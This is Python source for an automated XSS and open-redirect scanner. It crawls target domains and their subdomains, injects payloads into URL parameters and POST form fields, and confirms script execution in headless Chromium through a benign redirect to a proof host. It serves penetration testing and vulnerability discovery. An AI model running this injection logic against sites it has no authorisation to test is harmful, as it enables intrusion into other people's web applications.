                    url=base, parameter=pname, payload=payload, evidence=ev,
                    poc_url=poc_url, confirmed=confirmed, context=ctx_label,
                    cvss=cvss, host=urlparse(base).hostname or "",
                    exploit=exploit_info,
                )
                added += 1
                break  # one solid finding per param is enough
        return added

    # ---- form fields (POST) ----
    def test_form(self, form: dict) -> int:
        added = 0
        action = form["action"]
        if not self.scope.allows(action):
            return 0
        if form["method"] not in ("post", "get"):
            return 0
        fields = {i["name"]: "" for i in form["inputs"] if i["name"]}
        if form["method"] == "get":
            parsed_act = urlsplit(action)
            clean_action = urlunsplit((parsed_act.scheme, parsed_act.netloc, parsed_act.path, "", ""))
            existing_q = [(k, v) for k, v in parse_qsl(parsed_act.query, keep_blank_values=True) if k not in fields]
            get_params = existing_q + [(n, fields[n]) for n in fields]
            for inp in form["inputs"]:
                if self.stop_flag():
                    break
                name = inp["name"]
                if inp.get("type") in ("submit", "hidden"):
                    continue
                added += self._test_param(clean_action, name, fields.get(name, ""), params=get_params)
            return added

        for inp in form["inputs"]:
            if self.stop_flag():
                break
            name = inp["name"]
            if inp.get("type") in ("submit", "hidden"):
                continue
            if form["method"] == "post":
                data = dict(fields)
                data[name] = _build_canary_probe(self.marker)
                r = self._post(action, data)
                if r is None or self.marker not in r.text:
                    continue
                chars = _raw_reflection_check(r.text, self.marker)
                ctxs = find_contexts(r.text, self.marker)
                payloads = (
                    _collect_candidate_payloads(ctxs, chars, self.marker, self.js_exec)[: self.max_payloads]
                    if ctxs
                    else _pick_payloads("body", chars, self.marker, self.js_exec)[:3]
                )
                for payload, ctx_label in payloads:
                    if self.stop_flag():
                        break
                    data2 = dict(fields)
                    data2[name] = payload
                    r2 = self._post(action, data2)
                    time.sleep(self.delay)
                    if r2 is not None and self.js_exec in r2.text:
                        csp_info = evaluate_csp_xss_protection(getattr(r2, "headers", None))
                        self._add(
                            severity="HIGH",
                            title=f"Reflected XSS (POST) in '{name}' ({ctx_label})",
                            description=(
                                f"POST form field '{name}' on {action} reflects payload "
                                f"unencoded into {ctx_label} context. Execution proof JS "
                                f"redirects to {self.proof_url}."
                            ),
                            url=action, parameter=name, payload=payload,
                            evidence=f"POST reflection confirmed; context={ctx_label}. CSP: {csp_info['summary']}. "
                                     f"Browser proof not run for POST (needs prerender).",
                            poc_url=action, confirmed=False, context=ctx_label,
                            cvss=6.5, host=urlparse(action).hostname or "",
                        )
                        added += 1
                        break
        return added

    # ---- open redirect (bonus finding the user asked as redirect proof) ----
    _REDIRECT_PARAM_RE = re.compile(
        r"^(?:url|redirect(?:_uri|_url)?|ret(?:urn)?(?:_url|_to)?|next|goto|target|r|u|link|continue|dest(?:ination)?|forward|callback|redir|out|view|to|href)$",
        re.I,
    )

    def test_open_redirect(self, url: str) -> int:
        try:
            parsed = urlparse(url)
            base = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
            params = parse_qsl(parsed.query, keep_blank_values=True)
        except ValueError:
            return 0
        added = 0
        for pname, _ in params:
            if self.stop_flag():
                break
            if not self._REDIRECT_PARAM_RE.match((pname or "").strip()):
                continue
            qs = _replace_query_param(params, pname, self.proof_url)
            poc_url = base + "?" + qs
            r = self._get(poc_url)
            time.sleep(self.delay)
            if r is not None and r.status_code in (301, 302, 303, 307, 308):
                loc = r.headers.get("Location", "")
                # Host-aware check: a naive "google.com" substring match both
                # missed non-Google proof URLs and false-positived on any
                # Location that merely *contains* the proof host in its query.
                if _landed_target(loc, self.proof_host):
                    self._add(
                        vuln_type="Open Redirect",
                        severity="MEDIUM",
                        title=f"Open Redirect in '{pname}'",
                        description=(
                            f"Parameter '{pname}' causes server-side redirect to "
                            f"{self.proof_url}. Confirms unvalidated redirect; "
                            f"can be chained with XSS or phishing."
                        ),
                        url=base, parameter=pname,
                        payload=self.proof_url,
                        evidence=f"HTTP {r.status_code} Location: {loc}",
                        poc_url=poc_url,
                        confirmed=True, context="redirect",
                        cvss=5.4, host=urlparse(base).hostname or "",
                    )
                    added += 1
        return added

    def record_dom_sinks(self, dom_sinks: list[dict]) -> int:
        """Record deduplicated passive DOM XSS source-to-sink indicators found during crawling."""
        added = 0
        seen: set[tuple[str, str, str]] = set()
        for hit in dom_sinks or []:
            u = hit.get("url", "")
            src = hit.get("source", "")
            sink = hit.get("sink", "")
            key = (u, src, sink)
            if key in seen:
                continue
            seen.add(key)
            self._add(
                vuln_type="DOM XSS Sink Indicator",
                severity="MEDIUM",
                title=f"Potential DOM XSS flow ({src} -> {sink})",
                description=(
                    f"Script block on {u} references untrusted DOM source '{src}' "
                    f"alongside dangerous sink '{sink}'. Manual taint review recommended."
                ),
                url=u,
                parameter=src,
                payload=sink,
                evidence=hit.get("snippet", "")[:140],
                poc_url=u,
                confirmed=False,
                context="dom_sink",
                cvss=5.4,
                host=urlparse(u).hostname or "",
            )
            added += 1
        return added


# ── Browser confirmation (playwright optional) ────────────────────────────────

def _landed_target(url: str, proof_host: str) -> bool:
    """True only if the URL's host really is the proof host (or a subdomain).

    Compares parsed hostnames instead of naive substring matching on
    purpose: the PoC URL itself contains the proof host percent-encoded in
    its query string, so a naive "**google.**" glob matches the PoC and
    yields false positives (and would break for any non-Google proof URL).
    """
    host = (urlparse(url).hostname or "").lower()
    target = (proof_host or "").lower()
    if not target:
        return False
    return host == target or host.endswith("." + target)


def _landed_google(url: str) -> bool:
    """Backward-compatible wrapper: proof host = google.com."""
    return _landed_target(url, "google.com")


def browser_confirm_redirect(poc_url: str, wait_seconds: int = 10,
                             allow_interaction: bool = True,
                             proof_url: str = GOOGLE_PROOF_URL,
                             verify_ssl: bool | None = None) -> dict:
    """Load the PoC URL in headless Chromium; XSS confirmed if the benign JS
    redirect lands on the configured proof URL's host.
    Returns {confirmed, note, final_url, interaction_used}.
    If the payload does not auto-fire (e.g. autofocus/onfocus handlers in
    headless, where frames get no initial focus), a minimal realistic user
    interaction (Tab into the page) is simulated and reported separately
    via interaction_used — CRITICAL severity stays reserved for auto-fire."""
    _no = {"confirmed": False, "final_url": "", "interaction_used": False}
    try:
        proof_host = (urlparse(proof_url).hostname or "").lower()
    except ValueError:
        proof_host = ""
    if not proof_host:
        return {**_no, "note": f"invalid proof URL: {proof_url}"}
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return {**_no, "note": "playwright not installed"}
    if verify_ssl is None:
        from config import config as app_config
        eff_verify = bool(app_config.get("verify_ssl", True))
    else:
        eff_verify = bool(verify_ssl)
    try:
        with sync_playwright() as p:
            try:
                browser = p.chromium.launch(headless=True)
            except Exception as e:
                return {**_no, "note": f"chromium launch failed: {e}"}
            try:
                ctx = browser.new_context(ignore_https_errors=not eff_verify)
                page = ctx.new_page()
                page.goto(poc_url, wait_until="domcontentloaded", timeout=15000)
                # Poll the URL instead of wait_for_url(): works for any proof
                # host without building a host regex from user input.
                deadline = time.monotonic() + max(1, wait_seconds)
                while (time.monotonic() < deadline
                       and not _landed_target(page.url, proof_host)):
                    try:
                        page.wait_for_timeout(250)
                    except Exception as exc:
                        logger.debug("Playwright wait polling stopped: %s", exc)
                        break
                final = page.url
                interaction_used = False
                if not _landed_target(final, proof_host) and allow_interaction:
                    # Headless frames get no initial focus, so autofocus/onfocus
                    # never fires. Simulate one realistic keystroke: Tab focuses
                    # the first focusable element (the injected input).
                    interaction_used = True
                    try:
                        page.bring_to_front()
                    except Exception as exc:
                        logger.debug("bring_to_front unsupported/ignored: %s", exc)
                    for _ in range(3):
                        page.keyboard.press("Tab")
                        try:
                            page.wait_for_timeout(2000)
                        except Exception as exc:
                            logger.debug("Playwright Tab wait interrupted: %s", exc)
                            continue
                        if _landed_target(page.url, proof_host):
                            break
                    final = page.url
                confirmed = _landed_target(final, proof_host)
                if confirmed and interaction_used:
                    note = (f"JS execution confirmed after simulated user "
                            f"interaction (Tab) — browser landed on {final}")
                elif confirmed:
                    note = f"JS execution confirmed — browser landed on {final}"
                else:
                    note = f"no redirect observed (final={final})"
                return {
                    "confirmed": confirmed, "note": note,
                    "final_url": final, "interaction_used": interaction_used,
                }
            finally:
                browser.close()
    except Exception as e:
        return {**_no, "note": f"browser error: {e}"}


# ── Orchestrator ───────────────────────────────────────────────────────────────

class XSSHunter:
    """One target = one session. Feed it company domains, get findings + reports."""

    def __init__(self, targets: list[str], output_dir: str, cfg: dict | None = None,
                 on_log=None, on_finding=None, on_phase=None, stop_flag=None):
        from modules.reporter import _has_symlink_or_reparse_ancestor, _is_symlink_or_reparse, _scrub_report_text

        self.targets = [t.strip() for t in targets if t.strip()]
        self.out_dir = output_dir
        if _is_symlink_or_reparse(self.out_dir) or _has_symlink_or_reparse_ancestor(self.out_dir):
            raise ValueError(f"Refusing to use symlink or reparse output directory: {_scrub_report_text(self.out_dir)}")
        os.makedirs(self.out_dir, exist_ok=True)
        if _is_symlink_or_reparse(self.out_dir) or _has_symlink_or_reparse_ancestor(self.out_dir):
            raise ValueError(f"Refusing to use symlink or reparse output directory: {_scrub_report_text(self.out_dir)}")
        self.cfg = {
            "delay": 0.2, "timeout": 10, "max_pages": 40, "max_depth": 3,
            "max_params": 60, "max_payloads_per_param": 6,
            "verify_ssl": True, "user_agent": DEFAULT_UA,
            "confirm": True, "max_live_hosts": 25, "auto_exploit": True,
        }
        if cfg:
            self.cfg.update(cfg)
        try:
            self.proof_url, self.js_exec = normalize_proof_url(
                str(self.cfg.get("proof_url") or GOOGLE_PROOF_URL)
            )
        except ValueError as exc:
            self.proof_url, self.js_exec = GOOGLE_PROOF_URL, JS_EXEC
            (on_log or (lambda *a, **k: None))(
                f"invalid proof URL ({exc}) — falling back to {GOOGLE_PROOF_URL}",
                "warning",
            )
        # normalize back into cfg so XSSFinder re-derives the same value
        self.cfg["proof_url"] = self.proof_url
        self.on_log = on_log or (lambda *a, **k: None)
        self.on_finding = on_finding or (lambda *a: None)
        self.on_phase = on_phase or (lambda *a: None)
        self.stop_flag = stop_flag or (lambda: False)
        self.results: list[dict] = []

    def run(self) -> dict:
        from db.database import add_finding, log_scan, new_session

        started = datetime.now().isoformat()
        for t in self.targets:
            if self.stop_flag():
                break
            self._run_one(t, add_finding, log_scan, new_session)

        finished = datetime.now().isoformat()
        aggregate = {
            "started": started, "finished": finished,
            "targets": self.targets, "results": self.results,
            "js_exec_proof": self.js_exec,
            "proof_url": self.proof_url,
            "auto_exploit": bool(self.cfg.get("auto_exploit", True)),
        }
        from modules.reporter import _atomic_write_text, _scrub_report_obj

        # write atomic scrubbed raw json
        _atomic_write_text(
            os.path.join(self.out_dir, "xss_results.json"),
            json.dumps(_scrub_report_obj(aggregate), indent=2, ensure_ascii=False),
        )
        return aggregate

    def _run_one(self, raw_target: str, add_finding, log_scan, new_session):
        self.on_phase("target", raw_target)
        raw = raw_target.strip()
        if "://" not in raw:
            raw = "https://" + raw
        parsed = urlparse(raw)
        hostname = (parsed.hostname or "").lower()
        netloc = parsed.netloc.lower()  # host[:port] — needed for probing
        if not hostname:
            self.on_log(f"[!] cannot parse target: {raw_target}", "error")
            return
        scope = _Scope(hostname)
        session_id = new_session(raw_target, notes="XSS Hunter bot run")
        self.on_log(f"=== Target {raw_target} (session #{session_id}) ===", "info")

        # 1. subdomains
        self.on_phase("subdomains", raw_target)
        if _is_ip(hostname) or hostname in ("localhost",):
            subs = []
            self.on_log("IP/localhost target — subdomain enumeration skipped", "muted")
        else:
            self.on_log("[1/5] Discovering subdomains…", "info")
            subs = discover_subdomains(hostname, on_log=self.on_log)
            self.on_log(f"    {len(subs)} subdomain candidate(s)", "success")

        # 2. live probe
        self.on_phase("probe", raw_target)
        self.on_log("[2/5] Probing live hosts…", "info")
        hosts = [netloc or hostname] + [s for s in subs if scope.allows(f"https://{s}")]
        hosts = list(dict.fromkeys(hosts))[: int(self.cfg["max_live_hosts"])]
        live = probe_hosts(hosts, verify_ssl=self.cfg["verify_ssl"],
                           ua=self.cfg["user_agent"], stop_flag=self.stop_flag,
                           on_log=self.on_log)
        self.on_log(f"    {len(live)} live host(s)", "success")

        # 3. crawl each live host
        self.on_phase("crawl", raw_target)
        finder = XSSFinder(scope, self.cfg, stop_flag=self.stop_flag,
                           on_log=self.on_log, on_finding=self.on_finding)
        crawled_urls: list[str] = []
        all_forms: list[dict] = []
        for liveinfo in live:
            if self.stop_flag():
                break
            base = liveinfo["url"]
            self.on_log(f"[3/5] Crawling {base} …", "info")
            crawler = Crawler(base, scope, self.cfg,
                              stop_flag=self.stop_flag, on_log=self.on_log)
            c = crawler.crawl()
            crawled_urls.extend(p["url"] for p in c["pages"])
            all_forms.extend(c["forms"]) 
            self.on_log(f"    {len(c['pages'])} page(s), {len(c['forms'])} form(s), "
                        f"{len(c['param_urls'])} param URL(s)", "info")

            # 4. test params
            self.on_phase("test", raw_target)
            self.on_log("[4/5] Testing injection points…", "info")
            tested = 0
            for u in c["param_urls"][: int(self.cfg["max_params"])]:
                if self.stop_flag():
                    break
                finder.test_param_url(u)
                finder.test_open_redirect(u)
                tested += 1
            for form in c["forms"][:20]:
                if self.stop_flag():
                    break
                finder.test_form(form)
            finder.record_dom_sinks(c.get("dom_sinks", []))
            self.on_log(f"    tested {tested} param URL(s) + {len(c['forms'])} form(s)",
                        "info")

        # 5. per-target artifact + DB
        self.on_phase("save", raw_target)
        tf = finder.findings
        for f in tf:
            add_finding(
                session_id,
                vuln_type=f["vuln_type"], severity=f["severity"],
                title=f["title"], description=f["description"],
                url=f["url"], parameter=f["parameter"], payload=f["payload"],
                evidence=f["evidence"], cvss_score=f["cvss"],
            )
        log_scan(session_id, "xss_hunter", raw_target,
                 {"findings": len(tf), "live_hosts": len(live),
                  "subdomains": len(subs), "crawled": len(crawled_urls)})

        from modules.reporter import _atomic_write_text

        safe_host = re.sub(r"[^A-Za-z0-9._-]+", "_", hostname).strip("_") or "target"
        _atomic_write_text(os.path.join(self.out_dir, f"subdomains_{safe_host}.txt"), "\n".join(subs))
        _atomic_write_text(os.path.join(self.out_dir, f"crawled_{safe_host}.txt"), "\n".join(dict.fromkeys(crawled_urls)))

        self.results.append({
            "target": raw_target, "hostname": hostname, "session_id": session_id,
            "subdomains": subs, "live_hosts": live, "crawled_urls": crawled_urls,
            "forms": all_forms,
            "findings": tf,
        })
        self.on_log(f"[5/5] {hostname}: {len(tf)} finding(s) saved", "success")


def run_xss_hunt(targets: list[str], output_dir: str, cfg: dict | None = None,
                 on_log=None, on_finding=None, on_phase=None,
                 stop_flag=None) -> dict:
    """Convenience entry: run the bot and generate reports; returns aggregate + paths."""
    from modules.scanner.xss_report import generate_xss_report

    hunter = XSSHunter(targets, output_dir, cfg, on_log, on_finding, on_phase,
                       stop_flag)
    aggregate = hunter.run()
    paths = generate_xss_report(output_dir, aggregate)
    aggregate["report_paths"] = paths
    return aggregate
